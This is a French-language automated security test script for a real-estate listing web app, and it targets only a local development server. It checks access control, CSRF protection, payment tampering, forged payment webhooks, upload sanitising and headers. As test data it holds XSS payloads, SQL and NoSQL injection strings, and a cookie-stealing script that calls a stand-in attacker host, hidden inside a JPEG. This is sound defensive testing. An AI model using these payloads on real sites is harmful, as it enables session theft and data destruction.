/* Tests de sécurité : un « pirate » essaie de tricher sur les paiements et de lire les données des autres.
   Ils visent un serveur de DÉVELOPPEMENT local (jamais la production) et sa base de test :
     1. démarrer le serveur : OTP_WHATSAPP=off MODERATION_IMAGES=off npx next dev -p 3600
     2. lancer : npm run test:securite
   Le script crée ses propres comptes et annonces (adresses …@tests.keurbi), puis les supprime.
   Les vérifications automatiques de GitHub le lancent à chaque pull request. */
import { randomBytes } from "node:crypto";
import bcrypt from "bcryptjs";
import { PrismaClient } from "@prisma/client";
import sharp from "sharp";

const BASE = process.env.SECURITE_URL || "http://localhost:3600";
if (!/^http:\/\/(localhost|127\.0\.0\.1)(:\d+)?$/.test(BASE)) {
  console.error(`Refusé : ces tests créent et suppriment des données. Ils ne visent qu'un serveur local, pas ${BASE}.`);
  process.exit(2);
}

const db = new PrismaClient();
const DOMAINE = "@tests.keurbi";
const jeton = randomBytes(4).toString("hex");
const MDP = `Securite-${randomBytes(8).toString("hex")}-7`;

const resultats = [];
const verifier = (groupe, nom, ok, detail = "") => {
  resultats.push({ groupe, nom, ok, detail });
  console.log(`${ok ? "OK   " : "ÉCHEC"} [${groupe}] ${nom}${detail ? " — " + detail : ""}`);
};

async function appel(chemin, { methode = "GET", corps, cookie, origine = BASE, entetes = {} } = {}) {
  const h = { ...entetes };
  if (origine) h.origin = origine;
  if (cookie) h.cookie = cookie;
  if (corps !== undefined) h["content-type"] = "application/json";
  const r = await fetch(BASE + chemin, {
    method: methode,
    headers: h,
    body: corps === undefined ? undefined : typeof corps === "string" ? corps : JSON.stringify(corps),
    redirect: "manual",
  });
  const texte = await r.text();
  let json = null;
  try {
    json = JSON.parse(texte);
  } catch {
    // réponse non JSON (page HTML)
  }
  return { status: r.status, json, texte, entetes: r.headers };
}

let ipSuivante = 1;
async function connexion(email) {
  const r = await fetch(BASE + "/api/auth/connexion", {
    method: "POST",
    headers: { origin: BASE, "content-type": "application/json", "x-forwarded-for": `10.77.0.${ipSuivante++}` },
    body: JSON.stringify({ email, motDePasse: MDP }),
  });
  const setCookie = r.headers.get("set-cookie") ?? "";
  const m = setCookie.match(/keurbi_session=([^;]+)/);
  if (!m) throw new Error(`Connexion impossible pour ${email} : ${r.status} ${await r.text()}`);
  return { cookie: `keurbi_session=${m[1]}`, setCookie };
}

const boostDe = async (id) => (await db.bien.findUnique({ where: { id }, select: { boostJusquau: true } }))?.boostJusquau?.getTime() ?? null;

// ───────────── Préparation : comptes et annonces de test ─────────────
const hash = await bcrypt.hash(MDP, 10);
const C = {};
for (const [cle, role] of [
  ["acheteur", "acheteur"],
  ["acheteur2", "acheteur"],
  ["agence", "agence"],
  ["agent", "agent"],
  ["notaire", "notaire"],
  ["moderateur", "moderateur"],
  ["admin", "admin"],
]) {
  C[cle] = await db.utilisateur.create({
    data: { email: `securite-${cle}-${jeton}${DOMAINE}`, nom: `Test ${cle}`, role, motDePasseHash: hash, telephone: "770000000", ville: "Dakar" },
  });
}
const annonce = (auteur, n) =>
  db.bien.create({
    data: {
      reference: `KB-TEST-${jeton}-${n}`,
      titre: "Villa de test sécurité",
      type: "villa",
      superficie: 200,
      prix: 50_000_000n,
      region: "Dakar",
      ville: "Dakar",
      quartier: "Almadies",
      description: "Annonce créée par les tests de sécurité.",
      photo: "/api/fichiers/test",
      telephone: "770000000",
      agenceNom: auteur.nom,
      auteurId: auteur.id,
    },
  });
const BIEN_AGENCE = (await annonce(C.agence, 1)).id;
const BIEN_AGENT = (await annonce(C.agent, 2)).id;

const acheteur = await connexion(C.acheteur.email);
const acheteur2 = await connexion(C.acheteur2.email);
const agence = await connexion(C.agence.email);
const agent = await connexion(C.agent.email);
const notaire = await connexion(C.notaire.email);
const moderateur = await connexion(C.moderateur.email);
const admin = await connexion(C.admin.email);

try {
  const sansHash = (t) => !/motDePasseHash|\$2[aby]\$/.test(t);

  // ───────────── 1. Session et connexion ─────────────
  const G1 = "Connexion";
  verifier(G1, "Cookie de session HttpOnly (illisible par un script)", /HttpOnly/i.test(acheteur.setCookie));
  verifier(G1, "Cookie de session SameSite", /SameSite=Lax|SameSite=Strict/i.test(acheteur.setCookie));
  {
    const inconnu = await appel("/api/auth/connexion", {
      methode: "POST",
      corps: { email: `inconnu-${jeton}${DOMAINE}`, motDePasse: "Faux-12345678" },
      entetes: { "x-forwarded-for": "10.9.9.1" },
    });
    const faux = await appel("/api/auth/connexion", {
      methode: "POST",
      corps: { email: C.moderateur.email, motDePasse: "Faux-12345678" },
      entetes: { "x-forwarded-for": "10.9.9.2" },
    });
    verifier(
      G1,
      "Même message pour un compte inconnu et un mauvais mot de passe",
      inconnu.json?.erreur === faux.json?.erreur && inconnu.status === 401,
      inconnu.json?.erreur,
    );
  }
  {
    const r = await appel("/api/auth/moi", { cookie: "keurbi_session=" + "a".repeat(64) });
    verifier(G1, "Faux cookie de session refusé", !r.json?.utilisateur, `statut ${r.status}`);
  }
  {
    const r = await appel("/api/auth/moi", { cookie: acheteur.cookie });
    verifier(G1, "Session valide reconnue", r.json?.utilisateur?.email === C.acheteur.email);
    verifier(G1, "Aucune empreinte de mot de passe renvoyée", sansHash(r.texte));
  }
  {
    // Injection dans l'email de connexion
    const r = await appel("/api/auth/connexion", {
      methode: "POST",
      corps: { email: { $ne: null }, motDePasse: { $ne: null } },
      entetes: { "x-forwarded-for": "10.9.9.3" },
    });
    verifier(G1, "Injection d'objet dans la connexion refusée", r.status === 400 || r.status === 401, `statut ${r.status}`);
    const r2 = await appel("/api/auth/connexion", {
      methode: "POST",
      corps: { email: "' OR 1=1 --@x.sn", motDePasse: "' OR '1'='1" },
      entetes: { "x-forwarded-for": "10.9.9.4" },
    });
    verifier(G1, "Injection SQL dans la connexion sans effet", r2.status === 401, `statut ${r2.status}`);
  }

  // ───────────── 2. Protection contre les requêtes d'un autre site (CSRF) ─────────────
  const G2 = "Autre site (CSRF)";
  {
    const r = await appel("/api/utilisateurs", {
      methode: "PATCH",
      cookie: acheteur.cookie,
      origine: "https://pirate.example",
      corps: { email: C.acheteur.email, patch: { ville: "Piratée" } },
    });
    verifier(G2, "Requête venant d'un autre site refusée", r.status === 403, `statut ${r.status}`);
    const r2 = await appel("/api/paiements", {
      methode: "POST",
      cookie: agence.cookie,
      origine: null,
      entetes: { "sec-fetch-site": "cross-site" },
      corps: { objet: "boost", bienId: BIEN_AGENCE, jours: 7 },
    });
    verifier(G2, "Paiement déclenché depuis un autre site refusé", r2.status === 403, `statut ${r2.status}`);
  }

  // ───────────── 3. Informations personnelles ─────────────
  const G3 = "Données personnelles";
  {
    const r = await appel("/api/utilisateurs");
    verifier(G3, "Liste des comptes interdite sans connexion", r.status === 401, `statut ${r.status}`);
    const a = await appel("/api/utilisateurs", { cookie: acheteur.cookie });
    verifier(
      G3,
      "Un acheteur ne voit que son propre compte",
      a.json?.utilisateurs?.length === 1 && a.json.utilisateurs[0].email === C.acheteur.email,
      `${a.json?.utilisateurs?.length} compte(s)`,
    );
    verifier(G3, "Pas d'empreinte de mot de passe dans la liste", sansHash(a.texte));
    const n = await appel("/api/utilisateurs", { cookie: notaire.cookie });
    const autres = (n.json?.utilisateurs ?? []).filter((u) => u.email !== C.notaire.email);
    const fuite = autres.some((u) => u.telephone || u.whatsapp || u.kyc || u.releveBancaire || u.ville);
    verifier(G3, "Le notaire voit les acheteurs sans téléphone, identité ni banque", autres.length > 0 && !fuite, `${autres.length} acheteur(s)`);
    const m = await appel("/api/utilisateurs", { cookie: moderateur.cookie });
    verifier(G3, "Liste complète pour la modération, sans mot de passe", (m.json?.utilisateurs?.length ?? 0) > 5 && sansHash(m.texte));
  }
  {
    const r = await appel("/api/utilisateurs", {
      methode: "PATCH",
      cookie: acheteur.cookie,
      corps: { email: C.acheteur2.email, patch: { telephone: "770000000" } },
    });
    verifier(G3, "Modifier le profil d'un autre : refusé", r.status === 403, `statut ${r.status}`);
    const r2 = await appel("/api/utilisateurs", { methode: "PATCH", cookie: acheteur.cookie, corps: { email: C.acheteur.email, patch: { role: "admin" } } });
    verifier(G3, "Se donner le rôle administrateur : refusé", r2.status === 403, `statut ${r2.status}`);
    const r3 = await appel("/api/utilisateurs", {
      methode: "PATCH",
      cookie: acheteur.cookie,
      corps: { email: C.acheteur.email, patch: { statutKYC: "verifie" } },
    });
    verifier(G3, "Valider soi-même son identité : refusé", r3.status === 403 || r3.status === 400, `statut ${r3.status}`);
    const r4 = await appel("/api/utilisateurs", { methode: "PATCH", cookie: moderateur.cookie, corps: { email: C.acheteur.email, patch: { role: "admin" } } });
    verifier(G3, "Un modérateur ne peut pas changer un rôle", r4.status === 403, `statut ${r4.status}`);
    const r5 = await appel("/api/utilisateurs", {
      methode: "PATCH",
      cookie: acheteur.cookie,
      corps: { email: C.acheteur.email, patch: { suspendu: false, whatsapp: null } },
    });
    verifier(G3, "Toucher à la suspension ou au numéro WhatsApp : refusé", r5.status === 403, `statut ${r5.status}`);
    const r6 = await appel("/api/utilisateurs", {
      methode: "POST",
      cookie: moderateur.cookie,
      corps: { nom: "Pirate", email: `pirate-${jeton}${DOMAINE}`, role: "admin" },
    });
    verifier(G3, "Créer un compte admin sans être admin : refusé", r6.status === 403, `statut ${r6.status}`);
  }
  for (const chemin of ["/api/admin/paiements", "/api/admin/journal", "/api/admin/securite", "/api/admin/incidents", "/api/admin/demandes-profil"]) {
    const r = await appel(chemin, { cookie: acheteur.cookie });
    const r0 = await appel(chemin);
    verifier(
      G3,
      `${chemin} fermé aux non-admins`,
      (r.status === 401 || r.status === 403) && (r0.status === 401 || r0.status === 403),
      `acheteur ${r.status}, visiteur ${r0.status}`,
    );
  }
  {
    const r = await appel("/api/parametres", { methode: "PUT", cookie: moderateur.cookie, corps: { parametres: { prixBoost: 1 } } });
    verifier(G3, "Changer les tarifs sans être admin : refusé", r.status === 403, `statut ${r.status}`);
  }

  // ───────────── 4. Paiements ─────────────
  const G4 = "Paiements";
  // Active les paiements le temps du test (les paramètres d'origine sont remis à la fin).
  const avant = (await appel("/api/parametres", { cookie: admin.cookie })).json?.parametres;
  const flags = { ...avant.flags, boost: true, publicationPayante: true, abonnementsPayants: true };
  const act = await appel("/api/parametres", { methode: "PUT", cookie: admin.cookie, corps: { parametres: { ...avant, flags }, champs: ["flags"] } });
  verifier(G4, "(préparation) paiements activés localement", act.status === 200, `statut ${act.status}`);
  const prix7 = act.json?.parametres?.prixBoost7;

  try {
    {
      const r = await appel("/api/paiements", { methode: "POST", corps: { objet: "boost", bienId: BIEN_AGENCE, jours: 7 } });
      verifier(G4, "Payer sans être connecté : refusé", r.status === 401, `statut ${r.status}`);
    }
    // Montant envoyé par le navigateur : doit être ignoré.
    const p = await appel("/api/paiements", {
      methode: "POST",
      cookie: agence.cookie,
      corps: { objet: "boost", bienId: BIEN_AGENCE, jours: 7, montant: 1, amount: 1, prix: 1 },
    });
    verifier(G4, "Ouvrir un paiement pour sa propre annonce", p.status === 201, `statut ${p.status}`);
    const idPaiement = p.json?.id;
    const montantBase = idPaiement && (await db.paiementEnLigne.findUnique({ where: { id: idPaiement } }))?.montant;
    verifier(
      G4,
      "Le montant envoyé par le navigateur est ignoré (prix du serveur)",
      Number(montantBase) === prix7 && Number(montantBase) !== 1,
      `montant enregistré ${montantBase} F, tarif ${prix7} F`,
    );

    {
      const r = await appel("/api/paiements", { methode: "POST", cookie: agence.cookie, corps: { objet: "boost", bienId: BIEN_AGENT, jours: 7 } });
      verifier(G4, "Booster l'annonce d'un autre : refusé", r.status === 404, `statut ${r.status}`);
      const r2 = await appel("/api/paiements", { methode: "POST", cookie: agence.cookie, corps: { objet: "boost", bienId: BIEN_AGENCE, jours: 365 } });
      verifier(G4, "Durée inventée (365 jours) : refusée", r2.status === 400, `statut ${r2.status}`);
      const r3 = await appel("/api/paiements", { methode: "POST", cookie: agence.cookie, corps: { objet: "boost", bienId: BIEN_AGENCE, jours: -7 } });
      verifier(G4, "Durée négative : refusée", r3.status === 400, `statut ${r3.status}`);
      const r4 = await appel("/api/paiements", { methode: "POST", cookie: agence.cookie, corps: { objet: "abonnement", plan: "pro_notaire", mois: 1 } });
      verifier(G4, "Abonnement réservé à un autre métier : refusé", r4.status === 403, `statut ${r4.status}`);
      const r5 = await appel("/api/paiements", { methode: "POST", cookie: agence.cookie, corps: { objet: "abonnement", plan: "pro", mois: 6 } });
      verifier(G4, "Durée d'abonnement inventée (6 mois) : refusée", r5.status === 400, `statut ${r5.status}`);
      const r6 = await appel("/api/paiements", { methode: "POST", cookie: agence.cookie, corps: { objet: "publication", bienId: BIEN_AGENCE } });
      verifier(G4, "Payer la publication d'une annonce déjà en ligne : refusé", r6.status === 400, `statut ${r6.status}`);
    }
    {
      const r = await appel("/api/utilisateurs", { methode: "PATCH", cookie: agence.cookie, corps: { email: C.agence.email, patch: { plan: "promoteur" } } });
      verifier(G4, "S'offrir un abonnement payant sans payer : refusé", r.status === 403, `statut ${r.status}`);
      const r2 = await appel(`/api/annonces/${BIEN_AGENCE}`, { methode: "PATCH", cookie: agence.cookie, corps: { boost: true } });
      verifier(G4, "Se mettre en avant sans payer : refusé", r2.status === 403, `statut ${r2.status}`);
    }
    {
      const r = await appel(`/api/paiements/${idPaiement}`, { cookie: acheteur.cookie });
      verifier(G4, "Voir le paiement d'un autre : refusé", r.status === 404, `statut ${r.status}`);
      const r2 = await appel(`/api/paiements/${idPaiement}`);
      verifier(G4, "Voir un paiement sans être connecté : refusé", r2.status === 401, `statut ${r2.status}`);
      const r3 = await appel("/api/paiements/simulation", { methode: "POST", cookie: acheteur.cookie, corps: { id: idPaiement } });
      verifier(G4, "Valider le paiement d'un autre : refusé", r3.status === 404, `statut ${r3.status}`);
    }
    {
      // Fausse notification Wave : « ce paiement est réglé ».
      const faux = {
        type: "checkout.session.completed",
        data: { id: `simule_${idPaiement}`, client_reference: idPaiement, payment_status: "succeeded", amount: "1" },
      };
      const r = await appel("/api/paiements/wave", { methode: "POST", origine: null, corps: faux, entetes: { "wave-signature": "t=1,v1=" + "0".repeat(64) } });
      const statut = (await db.paiementEnLigne.findUnique({ where: { id: idPaiement } }))?.statut;
      verifier(G4, "Fausse notification Wave : le paiement n'est PAS validé", statut === "en_attente", `réponse ${r.status}, statut du paiement « ${statut} »`);
      const boost = (await boostDe(BIEN_AGENCE)) ?? "aucun";
      verifier(G4, "Fausse notification Wave : aucune mise en avant accordée", boost === "aucun", boost);
    }
    {
      // Paiement réglé (simulation locale) puis rejoué : l'effet ne doit s'appliquer qu'une fois.
      const r1 = await appel("/api/paiements/simulation", { methode: "POST", cookie: agence.cookie, corps: { id: idPaiement } });
      const b1 = await boostDe(BIEN_AGENCE);
      const r2 = await appel("/api/paiements/simulation", { methode: "POST", cookie: agence.cookie, corps: { id: idPaiement } });
      await Promise.all(
        [1, 2, 3].map(() => appel("/api/paiements/wave", { methode: "POST", origine: null, corps: { data: { client_reference: idPaiement } } })),
      );
      const b2 = await boostDe(BIEN_AGENCE);
      const jours = Math.round((b1 - Date.now()) / 86_400_000);
      verifier(G4, "Paiement réglé : mise en avant accordée une fois", r1.status === 200 && jours === 7, `${jours} jours`);
      verifier(G4, "Paiement rejoué : rien n'est accordé une 2e fois", r2.status === 404 && b1 === b2, `2e essai ${r2.status}`);
    }
    {
      const r = await appel("/api/paiements", { methode: "POST", cookie: agence.cookie, corps: "x".repeat(60_000) });
      verifier(G4, "Requête énorme refusée", r.status === 400, `statut ${r.status}`);
      const r2 = await appel("/api/paiements/wave", { methode: "POST", origine: null, corps: "{" + " ".repeat(120_000) + "}" });
      verifier(G4, "Notification Wave énorme refusée", r2.status === 413, `statut ${r2.status}`);
    }
  } finally {
    const remis = await appel("/api/parametres", { methode: "PUT", cookie: admin.cookie, corps: { parametres: avant, champs: ["flags"] } });
    verifier(G4, "(nettoyage) paramètres d'origine remis", remis.status === 200);
  }

  // ───────────── 5. Fichiers envoyés ─────────────
  const G5 = "Fichiers";
  {
    // Vraie photo avec position GPS et code caché dans un commentaire : elle doit être acceptée… mais nettoyée.
    const code = Buffer.from("<script>fetch('https://pirate.example/?c='+document.cookie)</script>");
    const photo = await sharp({ create: { width: 80, height: 60, channels: 3, background: "#2a7" } })
      .jpeg()
      .withExif({ IFD0: { Make: "TelephonePirate" }, IFD3: { GPSLatitudeRef: "N", GPSLatitude: "14/1 41/1 0/1" } })
      .toBuffer();
    const piege = Buffer.concat([photo.subarray(0, 2), Buffer.from([0xff, 0xfe, 0, code.length + 2]), code, photo.subarray(2)]);
    const envoi = await appel("/api/fichiers", {
      methode: "POST",
      cookie: agence.cookie,
      corps: { dataUrl: "data:image/jpeg;base64," + piege.toString("base64") },
    });
    verifier(G5, "Vraie photo acceptée", envoi.status === 201, `statut ${envoi.status}`);
    if (envoi.json?.url) {
      const servi = await fetch(BASE + envoi.json.url);
      const octets = Buffer.from(await servi.arrayBuffer());
      verifier(G5, "Code caché dans une photo : supprimé du fichier enregistré", !octets.includes("<script") && !octets.includes("pirate.example"));
      verifier(G5, "Position GPS et téléphone retirés de la photo", !octets.includes("TelephonePirate") && (await sharp(octets).metadata()).exif === undefined);
      verifier(
        G5,
        "Photo servie comme une image qu'on ne peut pas exécuter",
        servi.headers.get("content-type") === "image/jpeg" &&
          servi.headers.get("x-content-type-options") === "nosniff" &&
          /sandbox/.test(servi.headers.get("content-security-policy") ?? ""),
        `type ${servi.headers.get("content-type")}, CSP « ${servi.headers.get("content-security-policy")} »`,
      );
    }
    const lourde = "data:image/jpeg;base64," + Buffer.concat([photo, Buffer.alloc(5_100_000)]).toString("base64");
    const r0 = await appel("/api/fichiers", { methode: "POST", cookie: agence.cookie, corps: { dataUrl: lourde } });
    verifier(G5, "Fichier de plus de 5 Mo : refusé", r0.status === 400, `statut ${r0.status}`);
    // Grande photo légitime (bruit aléatoire, peu compressible) : acceptée sans faire tomber le serveur.
    const bruit = await sharp(randomBytes(2000 * 1550 * 3), { raw: { width: 2000, height: 1550, channels: 3 } })
      .jpeg({ quality: 100 })
      .toBuffer();
    const r1 = await appel("/api/fichiers", {
      methode: "POST",
      cookie: agence.cookie,
      corps: { dataUrl: "data:image/jpeg;base64," + bruit.toString("base64") },
    });
    verifier(G5, "Grande photo (plusieurs Mo) acceptée sans panne", r1.status === 201, `${(bruit.length / 1e6).toFixed(1)} Mo, statut ${r1.status}`);
    const html = "data:image/png;base64," + Buffer.from("<html><script>alert(document.cookie)</script></html>").toString("base64");
    const r = await appel("/api/fichiers", { methode: "POST", cookie: agence.cookie, corps: { dataUrl: html } });
    verifier(G5, "Page piégée déguisée en image : refusée", r.status === 400, `statut ${r.status}`);
    const svg = "data:image/svg+xml;base64," + Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>').toString("base64");
    const r2 = await appel("/api/fichiers", { methode: "POST", cookie: agence.cookie, corps: { dataUrl: svg } });
    verifier(G5, "Image SVG (peut contenir du code) : refusée", r2.status === 400, `statut ${r2.status}`);
    const r3 = await appel("/api/fichiers", { methode: "POST", cookie: acheteur.cookie, corps: { dataUrl: html } });
    verifier(G5, "Envoi de fichier par un acheteur : refusé", r3.status === 403, `statut ${r3.status}`);
    const r4 = await appel(`/api/annonces/${BIEN_AGENCE}`, { methode: "PATCH", cookie: agent.cookie, corps: { titre: "Annonce piratée par un autre" } });
    verifier(G5, "Modifier l'annonce d'un autre : refusé", r4.status === 403, `statut ${r4.status}`);
  }

  // ───────────── 5 bis. Pièces d'identité (privées) ─────────────
  const G9 = "Pièces d'identité";
  {
    const piece = async (texteCache = "") => {
      const photo = await sharp({ create: { width: 120, height: 80, channels: 3, background: "#ddd" } })
        .jpeg()
        .withExif({ IFD3: { GPSLatitudeRef: "N", GPSLatitude: "14/1 41/1 0/1" } })
        .toBuffer();
      const code = Buffer.from(texteCache);
      const data = texteCache ? Buffer.concat([photo.subarray(0, 2), Buffer.from([0xff, 0xfe, 0, code.length + 2]), code, photo.subarray(2)]) : photo;
      return { dataUrl: "data:image/jpeg;base64," + data.toString("base64") };
    };
    const anonymeEnvoi = await appel("/api/kyc/pieces", { methode: "POST", corps: await piece() });
    verifier(G9, "Envoi sans être connecté : refusé", anonymeEnvoi.status === 401, `statut ${anonymeEnvoi.status}`);
    const csrf = await appel("/api/kyc/pieces", { methode: "POST", cookie: acheteur.cookie, origine: "https://pirate.example", corps: await piece() });
    verifier(G9, "Envoi depuis un autre site (CSRF) : refusé", csrf.status === 403, `statut ${csrf.status}`);

    const pieges = await appel("/api/kyc/pieces", { methode: "POST", cookie: acheteur.cookie, corps: await piece("<script>alert(document.cookie)</script>") });
    verifier(G9, "Pièce envoyée par son titulaire : acceptée", pieges.status === 201, `statut ${pieges.status}`);
    const url = pieges.json?.url ?? "/api/fichiers/absent.jpg";
    const pdf = await appel("/api/kyc/pieces", {
      methode: "POST",
      cookie: acheteur.cookie,
      corps: { dataUrl: "data:image/jpeg;base64," + Buffer.from("%PDF-1.7 <script>").toString("base64") },
    });
    verifier(G9, "Faux document (PDF déguisé) : refusé", pdf.status === 400, `statut ${pdf.status}`);

    const lire = (cookie) => fetch(BASE + url, { headers: cookie ? { cookie } : {} });
    const anonyme = await lire();
    verifier(G9, "Pièce ouverte sans être connecté : introuvable", anonyme.status === 404, `statut ${anonyme.status}`);
    const autre = await lire(acheteur2.cookie);
    verifier(G9, "Pièce ouverte par un autre utilisateur : introuvable", autre.status === 404, `statut ${autre.status}`);
    const vendeur = await lire(agence.cookie);
    verifier(G9, "Pièce ouverte par une agence : introuvable", vendeur.status === 404, `statut ${vendeur.status}`);
    const titulaire = await lire(acheteur.cookie);
    const octets = Buffer.from(await titulaire.arrayBuffer());
    verifier(G9, "Pièce ouverte par son titulaire : autorisée", titulaire.status === 200, `statut ${titulaire.status}`);
    verifier(
      G9,
      "Pièce jamais gardée en cache",
      (titulaire.headers.get("cache-control") ?? "").includes("no-store"),
      titulaire.headers.get("cache-control") ?? "",
    );
    verifier(G9, "Code caché et GPS retirés de la pièce", !octets.includes("<script") && (await sharp(octets).metadata()).exif === undefined);
    const equipe = await lire(moderateur.cookie);
    verifier(G9, "Pièce ouverte par l'équipe de vérification : autorisée", equipe.status === 200, `statut ${equipe.status}`);

    // Dossier : chaque pièce doit être une pièce privée de la personne elle-même.
    const autrePiece = (await appel("/api/kyc/pieces", { methode: "POST", cookie: acheteur2.cookie, corps: await piece() })).json?.url;
    const dossier = (pieces) => ({ email: C.acheteur.email, patch: { statutKYC: "en_attente", kyc: { typeDocument: "CNI", numeroDocument: "1", ...pieces } } });
    const vol = await appel("/api/utilisateurs", {
      methode: "PATCH",
      cookie: acheteur.cookie,
      corps: dossier({ recto: autrePiece, verso: url, selfie: url, justificatif: url }),
    });
    verifier(G9, "Dossier avec la pièce de quelqu'un d'autre : refusé", vol.status === 400, `statut ${vol.status}`);
    const exterieur = await appel("/api/utilisateurs", {
      methode: "PATCH",
      cookie: acheteur.cookie,
      corps: dossier({ recto: "https://pirate.example/x.jpg", verso: url, selfie: url, justificatif: url }),
    });
    verifier(G9, "Dossier avec une adresse extérieure : refusé", exterieur.status === 400, `statut ${exterieur.status}`);
    const incomplet = await appel("/api/utilisateurs", { methode: "PATCH", cookie: acheteur.cookie, corps: dossier({ recto: url }) });
    verifier(G9, "Dossier incomplet : refusé", incomplet.status === 400, `statut ${incomplet.status}`);
    const brouillon = (await appel("/api/kyc/pieces", { methode: "POST", cookie: acheteur.cookie, corps: await piece() })).json?.url;
    const ok = await appel("/api/utilisateurs", {
      methode: "PATCH",
      cookie: acheteur.cookie,
      corps: dossier({ recto: url, verso: url, selfie: url, justificatif: url }),
    });
    verifier(G9, "Dossier complet avec ses propres pièces : accepté", ok.status === 200, `statut ${ok.status}`);
    const restant = brouillon ? await db.fichier.count({ where: { id: brouillon.split("/").pop() } }) : -1;
    verifier(G9, "Pièces inutilisées supprimées après l'envoi du dossier", restant === 0, `${restant} restante(s)`);
    const apres = await appel("/api/kyc/pieces", { methode: "POST", cookie: acheteur.cookie, corps: await piece() });
    verifier(G9, "Nouvel envoi pendant la revue du dossier : refusé", apres.status === 400, `statut ${apres.status}`);
    const fuite = await appel("/api/utilisateurs", { cookie: acheteur2.cookie });
    verifier(G9, "Le dossier n'apparaît pas aux autres utilisateurs", !fuite.texte.includes(url), `statut ${fuite.status}`);
  }

  // ───────────── 6. Inscription, mots de passe chiffrés ─────────────
  const G7 = "Inscription";
  {
    const email = `securite-inscrit-${jeton}${DOMAINE}`;
    const motDePasse = `Inscrit-${jeton}-2026`;
    const r = await appel("/api/auth/inscription", {
      methode: "POST",
      corps: { nom: "Pirate Inscrit", email, motDePasse, role: "admin", plan: "promoteur", statutKYC: "verifie" },
      entetes: { "x-forwarded-for": "10.9.9.20" },
    });
    const compte = await db.utilisateur.findUnique({ where: { email } });
    if (compte) C.inscrit = compte; // pour le ménage
    verifier(G7, "Inscription possible", r.status === 201 || r.status === 200, `statut ${r.status}`);
    verifier(
      G7,
      "Rôle, abonnement et identité envoyés à l'inscription : ignorés",
      compte?.role === "acheteur" && (compte?.plan ?? "gratuit") === "gratuit" && compte?.statutKYC !== "verifie",
      `rôle ${compte?.role}, plan ${compte?.plan ?? "aucun"}, identité ${compte?.statutKYC}`,
    );
    const h = compte?.motDePasseHash ?? "";
    verifier(G7, "Mot de passe chiffré (bcrypt, coût 12), jamais en clair", /^\$2[aby]\$12\$/.test(h) && !h.includes(motDePasse), h.slice(0, 7) + "…");
    const r2 = await appel("/api/auth/inscription", {
      methode: "POST",
      corps: { nom: "Pirate", email: `securite-faible-${jeton}${DOMAINE}`, motDePasse: "12345678" },
      entetes: { "x-forwarded-for": "10.9.9.21" },
    });
    verifier(G7, "Mot de passe trop faible refusé par le serveur", r2.status === 400, `statut ${r2.status}`);
    const r3 = await appel("/api/auth/inscription", {
      methode: "POST",
      corps: { nom: "Pirate", email: "<script>@x", motDePasse: `Inscrit-${jeton}-2026` },
      entetes: { "x-forwarded-for": "10.9.9.22" },
    });
    verifier(G7, "Email invalide refusé par le serveur", r3.status === 400, `statut ${r3.status}`);
  }

  // ───────────── 7. Code injecté (XSS) et SQL ─────────────
  const G8 = "Injections";
  {
    const piege = `Villa <script>alert('xss')</script><img src=x onerror=alert(1)> ${jeton}`;
    const r = await appel(`/api/annonces/${BIEN_AGENCE}`, { methode: "PATCH", cookie: agence.cookie, corps: { titre: piege } });
    const page = await appel(`/annonces/${BIEN_AGENCE}`, { cookie: acheteur.cookie });
    const brut = page.texte.includes("<script>alert('xss')</script>") || page.texte.includes("<img src=x onerror");
    verifier(
      G8,
      "Code caché dans un titre d'annonce : affiché comme du texte, jamais exécuté",
      r.status === 200 && page.status === 200 && page.texte.includes(jeton) && !brut,
      `page ${page.status}`,
    );
    for (const q of ["' OR '1'='1", '1; DROP TABLE "Utilisateur"; --', '%\' UNION SELECT "motDePasseHash" FROM "Utilisateur" --']) {
      const s = await appel(`/api/annonces?q=${encodeURIComponent(q)}&ville=${encodeURIComponent(q)}&prixMin=${encodeURIComponent(q)}`);
      verifier(G8, `Injection SQL dans la recherche sans effet : ${q.slice(0, 20)}…`, s.status === 200 && sansHash(s.texte), `statut ${s.status}`);
    }
    const encore = await db.utilisateur.count({ where: { id: C.acheteur.id } });
    verifier(G8, "La table des comptes est intacte", encore === 1);
    const lien = await appel("/api/incidents", {
      methode: "POST",
      cookie: acheteur.cookie,
      corps: { categorie: "technique", description: "Test de sécurité automatique, à ignorer.", page: "//pirate.example/faux" },
    });
    const incident = lien.json?.reference ? await db.incident.findFirst({ where: { reference: lien.json.reference } }) : null;
    verifier(
      G8,
      "Lien vers un autre site dans un signalement : retiré",
      !!incident && incident.page === null,
      `page enregistrée : ${incident?.page ?? "aucune"}`,
    );
    if (incident) await db.incident.delete({ where: { id: incident.id } });
  }

  // ───────────── 8. En-têtes de sécurité ─────────────
  const G6 = "En-têtes";
  {
    const r = await appel("/");
    const h = r.entetes;
    verifier(G6, "Politique de contenu (CSP)", !!h.get("content-security-policy"));
    verifier(G6, "Interdit d'afficher le site dans un cadre", h.get("x-frame-options") === "DENY");
    verifier(G6, "nosniff", h.get("x-content-type-options") === "nosniff");
    verifier(G6, "Technologie non annoncée", !h.get("x-powered-by"));
  }
} finally {
  // ───────────── Ménage ─────────────
  const ids = Object.values(C).map((c) => c.id);
  await db.paiementEnLigne.deleteMany({ where: { utilisateurId: { in: ids } } });
  await db.fichier.deleteMany({ where: { auteurId: { in: ids } } });
  await db.bien.deleteMany({ where: { auteurId: { in: ids } } });
  await db.utilisateur.deleteMany({ where: { id: { in: ids } } });
  await db.tentative.deleteMany({ where: { OR: [{ cle: { contains: jeton } }, { cle: { contains: "10.77.0." } }, { cle: { contains: "10.9.9." } }] } });
  await db.$disconnect();
}

const echecs = resultats.filter((r) => !r.ok);
console.log(`\n${resultats.length - echecs.length}/${resultats.length} vérifications de sécurité réussies`);
for (const e of echecs) console.log(`  ÉCHEC : [${e.groupe}] ${e.nom}`);
process.exit(echecs.length ? 1 : 0);
